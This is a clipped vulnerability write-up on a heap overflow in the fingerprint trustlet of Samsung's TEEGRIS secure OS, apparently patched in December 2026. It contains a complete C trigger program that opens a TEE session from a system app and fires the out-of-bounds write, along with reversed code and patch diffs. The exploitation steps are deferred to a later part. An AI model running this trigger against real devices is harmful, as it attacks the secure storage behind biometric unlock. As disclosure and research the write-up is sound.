---
title: "Taming TEEGRIS: A heap overflow in Samsung’s fingerprint trustlet"
source: https://mathewsolnik.com/writeups/taming-teegris-part1/
source_host: mathewsolnik.com
clip_date: 2026-12-16T10:36:45+08:00
trace_id: a181db65-25fa-43d6-9ad7-1f04ffe5c6a5
content_hash: 3152b9d37f4d38d5fc9f76c874a1955e76b5fe5fe79a1adc56dffa948792e0be
status: synced
tags: []
series: null
feed_source: Mathew Solnik·移动TEE/漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43875244-d011-81ff-918b-e0309a4bcbec
ioc:
  cves:
    - CVE-2021-25444
    - CVE-2026-21196
    - CVE-2026-21199
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

## Background

This bug is the final privilege-escalation step in a remote chain I've been building. Samsung fixed it in SMR Dec-2026 Release 1 — the [December bulletin](https://security.samsungmobile.com/securityUpdate.smsb) lists it as SVE-2026-3273 / CVE-2026-21196 and credits [Andrew Boni](https://andrewboni.com/security/cve-2026-21196/) for the report. Rather than keep the analysis private, I'm publishing it.

Part 1 covers the bug, how it's reached, and the initial steps to exploiting it. The reachability internals and the Secure-World heap weaknesses that make this bug class exploitable are still unpatched on shipping devices, so they are deferred to part 2.

## Summary

The FINGE TA has a fast path in its `load_bds` command that copies a fixed `0x271000` bytes into a `0x300000` -byte heap buffer while validating only that an attacker-controlled `index` is `< 4`. With `index == 1` the copy starts `2,560,000` bytes into a `3,145,728` -byte allocation and runs 1,974,272 bytes (~1.88 MiB) past its end — an attacker-controlled, byte-granular, linear overflow of the trustlet's Secure-World heap, reachable from an ordinary platform app without going through the fingerprint HAL. Turning it into trustlet code execution requires corrupting the Secure-World allocator's metadata and then defeating the Secure World's address-space randomization. The randomization step is covered in part 2.

## TEEGRIS and the FINGE trustlet

TEEGRIS is Samsung's in-house TEE operating system, used on Exynos devices (it replaced Trustonic's Kinibi around 2019). It runs in the Secure World of ARM TrustZone, isolated from Android: trusted applications (TAs, also called trustlets) execute in secure userspace above a small secure kernel, and the normal-world Android stack can only reach them through a defined command interface. TAs are signed ELF binaries that expose a GlobalPlatform command interface; a normal-world process opens a session to a TA by UUID and invokes numbered commands, passing parameters through shared memory. Normally a vendor HAL owns that session and mediates every command.

FINGE is the fingerprint trustlet (UUID ending `46494e474502`). It is the Secure-World side of biometric authentication: enrolling and matching fingerprint templates, and handling the sealed template store and the authentication tokens that gate biometric unlock. It runs with the Secure World's privileges and holds data Android is not meant to see, which is why code execution inside it is a meaningful escalation target.

## Attacker model

The starting point is code execution in a platform-signed application in the `system_app` SELinux domain: `uid 1000`, the shared system-app label.

From that position, a process can open a session to the fingerprint trustlet directly, as the fingerprint HAL would, without involving the HAL. The reasons that is possible — the kernel driver's access model and the trustlet's own caller checks — are unchanged on current devices, so they are covered in part 2.

## The bug

The TA's invoke entry point gates on a fixed parameter shape, then its dispatcher routes command `0xC` (12) into the routine I'll call `load_bds`. Only one buffer layout reaches it: a single `MEMREF_INOUT` slot of exactly `0xC0000C` bytes.

TA entry point and dispatcher (reconstructed)

```cpp
// TA_InvokeCommandEntryPoint — only this parameter shape reaches the dispatcher
if (paramTypes != 7)                    // slot 0 = MEMREF_INOUT, slots 1..3 = NONE
    return TEE_ERROR_BAD_PARAMETERS;
if (params[0].memref.size != 0xC0000C)  // exactly 12,582,924 bytes
    return 0;                           // logs and bails; load_bds not reached

uint8_t *a1 = params[0].memref.buffer;  // the shared buffer

switch (commandID) {
    // ...
    case 0xC:                           // dispatcher (sub_CF2CC) routes 0xC here
        return load_bds(a1);
    // ...
}
```

`load_bds` reads a control sub-opcode and its parameters from fixed offsets inside that buffer. The sub-opcode is at `buf+12`; the load fast path is sub-op `0x51` (decimal `81` in the decompiler output — not hex `0x81`). Reconstructed from the trustlet binary, with the two copy paths shown together:

```cpp
int load_bds(uint8_t *a1)
{
    uint8_t  subop        = *(uint8_t  *)(a1 + 12);        // control sub-opcode
    uint32_t index        = *(uint32_t *)(a1 + 8);
    uint32_t in_param_len = *(uint32_t *)(a1 + 2560272);

    if (subop != 0x51)
        return handle_other_control_op(a1);                // only 0x51 reaches the load path below

    if (index >= 4) {                                      // the ONLY bound on index
        // "CONTROL_OP load_bds invalid index %d"
        return 51;
    }

    if (index == 0)                                        // (re)allocate the target on index 0
        bds_buf = TEE_Malloc(0x300000);                    // 3,145,728 bytes

    if (in_param_len == 2560000) {
        // ---- FAST PATH ----
        // note what is absent: the generic path's
        //   if (2560000*index + len > 0x300000) reject;
        memcpy(bds_buf + 2560000 * index,                  // dest scales with index
               a1 + 272,                                   // attacker bytes
               0x271000);                                  // fixed 2,560,000 bytes
    } else {
        // ---- generic path: the bound the fast path omits ----
        if (2560000 * index + in_param_len > 0x300000) {
            // "bds_buffer out_of_range"
            return 85;
        }
        memcpy(bds_buf + 2560000 * index, a1 + 272, in_param_len);
    }
    return 0;
}
```

`bds_buf` is `3,145,728` bytes. On the fast path the destination is `bds_buf + 2,560,000 * index`, the length is a fixed `0x271000` = `2,560,000`, and `index` is validated only as `< 4`. The generic path checks `2,560,000*index + len <= 0x300000`; the fast path does not.

```
dest start : bds_buf + 2,560,000
copy end   : bds_buf + 2,560,000 + 2,560,000 = bds_buf + 5,120,000
buffer end : bds_buf + 3,145,728
overrun    : 5,120,000 - 3,145,728 = 1,974,272 bytes   (~1.88 MiB)
```

A single invoke writes `1,974,272` attacker-chosen bytes past the end of a live heap buffer. There are no intervening length fields to preserve; every byte of the overrun is attacker-controlled. `index` 2 or 3 would overrun further, but 1 is sufficient.

## Reaching the TA

The path to the trustlet is the standard GlobalPlatform TEE Client layer, implemented by the vendor library `libteecl.so`: `TEEC_InitializeContext` → `TEEC_OpenSession` → `TEEC_AllocateSharedMemory` → `TEEC_InvokeCommand`. The client does what any TEE client does, from a process that is not expected to.

One constraint matters downstream: FINGE's manifest is `singleInstance=1, multiSession=0`. One session exists at a time, and the fingerprint HAL normally holds it, so an attacker `OpenSession` succeeds only during an idle window (the instance is not pinned between uses). On a rooted test unit the instance can be released deterministically; a real exploit has to win that timing window, which I did not characterize.

## Triggering the overflow

The following opens a session, registers the shared buffer, and fires the overflow. It uses the GlobalPlatform TEE Client API for transport.

```cpp
/* FINGE load_bds heap overflow — trigger via the GlobalPlatform TEE Client API. */
#include <stdint.h>
#include <string.h>
#include <tee_client_api.h>

static const TEEC_UUID FINGE_UUID = {
    0x00000000, 0x0000, 0x0000,
    { 0x00,0x00, 0x46,0x49,0x4e,0x47,0x45,0x02 }   /* ..FINGE. */
};
#define SHMEM_SIZE        0xC0000Cu     /* 12,582,924 — the required buffer size */
#define CMD_LOAD_BDS      12u           /* dispatcher case 0xC                    */

#define SUBOP_LOAD        0x51u         /* load_bds fast path (0x51, not 0x81)    */
#define OFF_INDEX         8u            /* checked only `< 4` on the fast path    */
#define OFF_SUBOP         12u
#define OFF_PAYLOAD       272u          /* memcpy source                          */
#define OFF_IN_PARAM_LEN  2560272u      /* fast-path selector                     */
#define OFF_OUT_PARAM_LEN 8851476u

#define FASTPATH_INLEN    2560000u      /* in_param_len must equal this           */
#define COPY_LEN          0x271000u     /* 2,560,000 — fixed memcpy length        */
#define BDS_STRIDE        2560000u      /* dest = bds + 2,560,000 * index         */
#define BDS_ALLOC         0x300000u     /* bds_buf = TEE_Malloc(0x300000)         */

static void put32(uint8_t *b, size_t off, uint32_t v) { memcpy(b + off, &v, 4); }
static void put8 (uint8_t *b, size_t off, uint8_t  v) { b[off] = v; }

/* one invoke: paramTypes=7 (slot0 MEMREF_INOUT, rest NONE), whole buffer in slot 0 */
static uint32_t invoke(TEEC_Session *s, TEEC_SharedMemory *shm)
{
    TEEC_Operation op; memset(&op, 0, sizeof op);
    op.paramTypes = TEEC_PARAM_TYPES(TEEC_MEMREF_WHOLE,
                                     TEEC_NONE, TEEC_NONE, TEEC_NONE);
    op.params[0].memref.parent = shm;          /* size is the registered SHMEM_SIZE */
    uint32_t origin = 0;
    return TEEC_InvokeCommand(s, CMD_LOAD_BDS, &op, &origin);
}

int run(TEEC_Session *s, TEEC_SharedMemory *shm)
{
    uint8_t *buf = (uint8_t *)shm->buffer;      /* the mapped 0xC0000C region */

    /* index 0, fast path: bds_buf = TEE_Malloc(0x300000). 2,560,000 into 3,145,728
     * fits. index 1 reuses this bds_buf, so index 0 must run first. */
    memset(buf, 0, 128);
    put32(buf, OFF_INDEX, 0);
    put8 (buf, OFF_SUBOP, SUBOP_LOAD);
    put32(buf, OFF_IN_PARAM_LEN,  FASTPATH_INLEN);
    put32(buf, OFF_OUT_PARAM_LEN, 0);
    invoke(s, shm);

    /* index 1: dest = bds_buf + 2,560,000; copy = 2,560,000; buffer end =
     * bds_buf + 3,145,728 → 1,974,272 bytes past the end. The payload at +272
     * is attacker-controlled; here it is a marker byte. */
    memset(buf + OFF_PAYLOAD, 0x41, FASTPATH_INLEN);
    put32(buf, OFF_INDEX, 1);
    put8 (buf, OFF_SUBOP, SUBOP_LOAD);
    put32(buf, OFF_IN_PARAM_LEN,  FASTPATH_INLEN);
    put32(buf, OFF_OUT_PARAM_LEN, 0);
    return invoke(s, shm);
}

int main(void)
{
    TEEC_Context ctx; TEEC_Session sess;
    TEEC_SharedMemory shm; memset(&shm, 0, sizeof shm);
    uint32_t origin = 0;

    if (TEEC_InitializeContext(NULL, &ctx) != TEEC_SUCCESS) return 1;
    if (TEEC_OpenSession(&ctx, &sess, &FINGE_UUID,
                         TEEC_LOGIN_PUBLIC, NULL, NULL, &origin) != TEEC_SUCCESS)
        return 2;                               /* contends with the HAL; retry in an idle window */

    shm.size  = SHMEM_SIZE;
    shm.flags = TEEC_MEM_INPUT | TEEC_MEM_OUTPUT;
    if (TEEC_AllocateSharedMemory(&ctx, &shm) != TEEC_SUCCESS) return 3;

    run(&sess, &shm);

    TEEC_ReleaseSharedMemory(&shm);
    TEEC_CloseSession(&sess);
    TEEC_FinalizeContext(&ctx);
    return 0;
}
```

Placing a live allocator chunk in the overrun's path so the corruption is usable, and the step from there to code execution, depend on the Secure-World allocator and are covered in part 2.

On `paramTypes`: the client passes `TEEC_PARAM_TYPES(TEEC_MEMREF_WHOLE, NONE, NONE, NONE)`. The framework translates `MEMREF_WHOLE` into what the TA sees — `MEMREF_INOUT` in slot 0 — using the shared memory's registered direction (`INPUT|OUTPUT`), and presents the registered size (`0xC0000C`). The value the TA checks is the translated `paramTypes == 7`, not the client-side constant.

On building: `tee_client_api.h` is the GlobalPlatform TEE Client API header (from the vendor TEE SDK, or OP-TEE's `optee_client` as a spec-compatible stand-in — the struct ABI has to match the device's library). The implementation lives in the device's `libteecl.so`, so link against that (`-lteecl`), not `libteec`. The on-device runs took the equivalent path of `dlopen` -ing `libteecl.so` and resolving the `TEEC_*` symbols with the structs declared locally, which needs no header or library at build time.

## Testing

A staged client was run on the device:

-   Transport: `system_app` -context code ran `TEEC_OpenSession(FINGE)`, registered the `0xC0000C` buffer, and invoked a verified no-op command, which returned success with no HAL involvement. The session was opened during a window when the HAL had released the instance.
-   Overflow: with sub-op `0x51`, the `index == 1` fast path runs. Ungroomed, the invoke returns an error, the handler leaves its pre-seeded status slots unwritten, and the TA's single instance is unusable afterward — behavior consistent with the trustlet faulting during the out-of-bounds copy.
-   Next step: converting the overwrite into code execution means defeating the Secure World's address randomization, covered below and in part 2.

## Address randomization

A controlled heap overwrite is not yet code execution. The Secure World randomizes its userspace mappings, so a reliable write and the step to PC control need some knowledge of the layout. The usual approach is an information leak: getting the trustlet, or something reachable alongside it, to return a live pointer to recover a base address from. That work continues in part 2.

## The December patch

The December 2026 maintenance release adds the missing check to the fast path. Comparing the vulnerable handler against the patched one, the fast path gains two changes: it rejects any non-zero `index`, and it copies to the buffer base rather than to `base + 2,560,000 * index`.

```
if (in_param_len == 2560000) {
    memcpy(bds_buf + 2560000 * index,     // index scales the destination, unchecked
           a1 + 272, 0x271000);
}
```

```cpp
if (in_param_len != 2560000) {
    // generic path, unchanged
    if (2560000 * index + in_param_len > 0x300000) {
        // "bds_buffer out_of_range"
        return 85;
    }
    memcpy(bds_buf + 2560000 * index, a1 + 272, in_param_len);
} else {
    // ---- FAST PATH ----
    if (index != 0) {                      // <-- added: index must be 0
        // "bds_buffer out_of_range"
        *(uint32_t *)(a1 + 6291468) = 85;  // result slot = error
        return 85;
    }
    memcpy(bds_buf, a1 + 272, 0x271000);   // <-- copy to base; index no longer scales the dest
}
```

`0x271000` to offset `0` fits inside the `0x300000` allocation, so with `index` forced to `0` the out-of-bounds write is gone. Confirmed by diffing a pre-fix build against a post-fix one: this `index` gate is the only change at this site.

The fix is narrow. The surrounding weaknesses are unchanged: the path by which a platform app reaches a root-owned trustlet, the state of the Secure-World heap allocator, and the mitigations that should have caught this bug class. I checked several of these against the post-fix build and they are the same. They are the subject of part 2.

As an aside, the same release fixed a second, unrelated FINGE bug — CVE-2026-21199 / SVE-2026-3628, credited to Christopher Wade — a time-of-check/time-of-use flaw in the trustlet's secure-object unwrap path, reachable through the same command interface. The patch adds a creator check before the unwrap, using a function that was absent from the vulnerable build entirely:

```
// vulnerable: unwrap a caller-referenced sealed object, no creator binding
result = TEES_UnwrapSecureObject(obj, ...);
```

```go
// patched: bind the object to its creator (self, or a named TA) first
if (TEES_CheckSecureObjectCreator(obj, ..., &creator_class))
    return error;   // "CheckSecureObjectCreator ... fail"
result = TEES_UnwrapSecureObject(obj, ...);
```

It's a different bug class from the overflow and is not part of this chain.

## Further reading

Prior work on TEEGRIS:

-   [Breaking TEE Security (three-part series)](https://www.keysight.com/blogs/en/tech/nwvs/2021/02/23/breaking-tee-security-part-1) — Riscure (now Keysight), 2021. TEEGRIS internals, trusted-application exploitation, and kernel privilege escalation on the Galaxy S10.
-   [GlobalConfusion: TrustZone Trusted Application 0-Days by Design](https://www.usenix.org/conference/usenixsecurity24/presentation/busch-globalconfusion) — Busch, Mao, Payer (EPFL), USENIX Security 2024. A GlobalPlatform type-confusion flaw affecting multiple TEEs, TEEGRIS among them; relevant to the TA parameter model this bug uses.
-   [Trust Dies in Darkness: Shedding Light on Samsung's TrustZone Keymaster Design](https://www.usenix.org/conference/usenixsecurity22/presentation/shakevsky) — Shakevsky, Ronen, Wool, USENIX Security 2022 (CVE-2021-25444). Attacks the Keymaster TA running under TEEGRIS.
